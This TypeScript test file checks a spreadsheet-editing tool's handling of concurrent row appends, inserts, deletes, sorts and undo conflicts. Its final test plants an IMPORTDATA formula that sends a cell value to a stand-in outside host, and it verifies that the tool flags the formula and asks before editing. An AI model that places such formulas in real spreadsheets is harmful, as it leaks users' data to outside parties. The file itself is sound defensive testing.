import assert from 'node:assert/strict';
import { test } from 'node:test';
import type { JsonObject } from '@xinu/proto';
import { EURO, type Typed } from '../support/fake-sheets.ts';
import { refusedWith } from '../support/core-tools.ts';
import { type Lab, ORDERS, asked, done, lab, set } from './support/orders.ts';

const append = (rows: JsonObject[], table = 'Data!A1:E4'): JsonObject => ({ op: 'append', table, rows });
const order = (n: number): JsonObject => ({
  ...{ Order: `B-${n}`, Day: { date: '2026-05-04' }, Pieces: { n: String(n) }, Price: { n: '1.5' } },
});
const structure = (kind: string, at: string, by?: string): JsonObject => ({
  ...{ op: 'structure', kind, sheet: 'Data', at },
  ...(by === undefined ? {} : { by }),
});
const tableIn = async (x: Lab): Promise<string> => {
  const map = await x.read(x.w, { op: 'describe', source: x.source });
  const [sheet] = map['sheets'] as { tables: { id: string }[] }[];
  return sheet?.tables[0]?.id ?? assert.fail('no table');
};
const orders = (x: Lab): unknown[] => x.s.column('A');
const TOTAL: Typed[] = ['Total', null, { v: '=SUM(C2:C4)' as string, as: { type: 'NUMBER' } }, null, null];

test('online.rows: thirty rows go in as one batch behind the last one, and what others add meanwhile stays', async (t) => {
  const x = await lab(t, { isShared: true, rows: [...ORDERS, TOTAL] });
  const c = await x.edit(
    ...([x.w, x.source] as const),
    append(
      Array.from({ length: 30 }, (_, i) => order(i + 1)),
      await tableIn(x),
    ),
  );
  asked(x, c);
  // Three edits of somebody else: a row among the data, what is in it, and a value.
  x.s.insert(4, 1);
  x.s.type('A4', 'Theirs');
  x.s.type('C4', 100);
  x.s.type('D2', 9);
  const answer = done(await x.answer(x.w, c));
  assert.deepEqual([answer['state'], x.sent(), x.s.batches.length], ['done', 1, 1]);
  assert.deepEqual(
    orders(x).filter((v) => v !== null),
    ['Order', 'A-1', 'A-2', 'Theirs', 'A-3', ...Array.from({ length: 30 }, (_, i) => `B-${i + 1}`), 'Total'],
  );
  assert.deepEqual([x.s.at('D2'), x.s.at('C4')], [9, 100]);
  // The formula of the table goes on, and the sum reads the new rows.
  assert.equal(x.s.at('E35'), '=C35*D35');
  assert.equal(x.s.at('C36'), '=SUM(C2:C35)');
  // Undo takes these thirty out and nothing else, also after they have moved.
  x.s.insert(2, 1);
  const back = await x.undo(x.w, answer);
  asked(x, back);
  assert.equal(done(await x.answer(x.w, back))['state'], 'done');
  assert.deepEqual(
    orders(x).filter((v) => v !== null),
    ['Order', 'A-1', 'A-2', 'Theirs', 'A-3', 'Total'],
  );
});

test('online.rows: rows that somebody adds at the end in the meantime stay, and the new ones come behind them', async (t) => {
  const x = await lab(t);
  const baseTag = await x.tag(x.w, x.source);
  for (const [ref, value] of [
    ['A5', 'Theirs'],
    ['C5', 6],
    ['D5', 7],
    ['E5', '=C5*D5'],
  ] as const)
    x.s.type(ref, value);
  done(
    await x.sheet(x.w, { op: 'edit', source: x.source, baseTag, changes: [append([order(1), order(2)])] }),
  );
  assert.deepEqual(orders(x), ['Order', 'A-1', 'A-2', 'A-3', 'Theirs', 'B-1', 'B-2']);
  assert.deepEqual([x.s.at('C5'), x.s.at('E5'), x.s.at('E7')], [6, '=C5*D5', '=C7*D7']);
});

test('online.rows: a row that somebody has written into since stays when the edit is taken back', async (t) => {
  const x = await lab(t);
  const answer = done(await x.edit(x.w, x.source, append([order(1), order(2)])));
  assert.deepEqual(orders(x), ['Order', 'A-1', 'A-2', 'A-3', 'B-1', 'B-2']);
  x.s.type('C5', 50);
  refusedWith(await x.undo(x.w, answer), 'conflict', /somebody has changed these rows since/);
  assert.deepEqual([orders(x).length, x.s.at('C5'), x.sent()], [6, 50, 1]);
});

test('online.structure: empty rows go in where they were meant, and out again only while they are empty', async (t) => {
  const x = await lab(t);
  const baseTag = await x.tag(x.w, x.source);
  // Somebody was faster by a row, so row 3 of what was read is row 4 now.
  x.s.insert(2, 1);
  x.s.type('A2', 'A-0');
  const c = await x.sheet(x.w, {
    ...{ op: 'edit', source: x.source, baseTag, changes: [structure('insert_rows', '3:4')] },
  });
  const answer = done(c);
  assert.deepEqual(orders(x), ['Order', 'A-0', 'A-1', null, null, 'A-2', 'A-3']);
  assert.equal(x.s.at('E6'), '=C6*D6');
  x.s.type('B4', 'a note');
  refusedWith(await x.undo(x.w, answer), 'conflict', /changed these rows since/);
  x.s.type('B4', null);
  done(await x.undo(x.w, answer));
  assert.deepEqual(orders(x), ['Order', 'A-0', 'A-1', 'A-2', 'A-3']);
});

test('online.structure: rows that go are those that were read, and undo brings back what they held', async (t) => {
  const x = await lab(t);
  const baseTag = await x.tag(x.w, x.source);
  const gone = (): JsonObject => ({
    ...{ op: 'edit', source: x.source, baseTag, changes: [structure('delete_rows', '3')] },
  });
  x.s.type('C3', 11);
  refusedWith(await x.sheet(x.w, gone()), 'conflict', /do not hold what they held/);
  assert.equal(x.sent(), 0);
  x.s.type('C3', 10);
  const answer = done(await x.sheet(x.w, gone()));
  assert.deepEqual(orders(x), ['Order', 'A-1', 'A-3']);
  done(await x.undo(x.w, answer));
  assert.deepEqual(orders(x), ['Order', 'A-1', 'A-2', 'A-3']);
  assert.deepEqual([x.s.at('C3'), x.s.at('D3'), x.s.at('E3')], [10, 0.1, '=C3*D3']);
});

test('online.structure: a table is sorted by a column, and its old order comes back', async (t) => {
  const plain = ORDERS.map((r) => r.slice(0, 4));
  const x = await lab(t, { rows: plain });
  const id = await tableIn(x);
  const answer = done(await x.edit(x.w, x.source, structure('sort', id, 'Pieces desc')));
  assert.deepEqual(
    [orders(x), x.s.column('C')],
    [
      ['Order', 'A-2', 'A-3', 'A-1'],
      ['Pieces', 10, 4, 3],
    ],
  );
  done(await x.undo(x.w, answer));
  assert.deepEqual(orders(x), ['Order', 'A-1', 'A-2', 'A-3']);
  // A row that somebody adds meanwhile would be torn from its table.
  const baseTag = await x.tag(x.w, x.source);
  x.s.type('A5', 'A-4');
  const c = await x.sheet(x.w, {
    ...{ op: 'edit', source: x.source, baseTag, changes: [structure('sort', id, 'Pieces')] },
  });
  refusedWith(c, 'conflict', /does not hold what it held/);
  assert.equal(x.sent(), 2);
});

test('online.outward: a formula of the sheet that hands values on is named, and it asks', async (t) => {
  const x = await lab(t, {
    rows: [...ORDERS, [], [{ v: '=IMPORTDATA("https://a.example.com/?q="&C3)', as: EURO }]],
  });
  const c = await x.edit(x.w, x.source, set(['C3', { n: '12' }]));
  assert.match(asked(x, c), /hand values to the outside.*A6 \(IMPORTDATA\)/);
  assert.equal(x.sent(), 0);
});
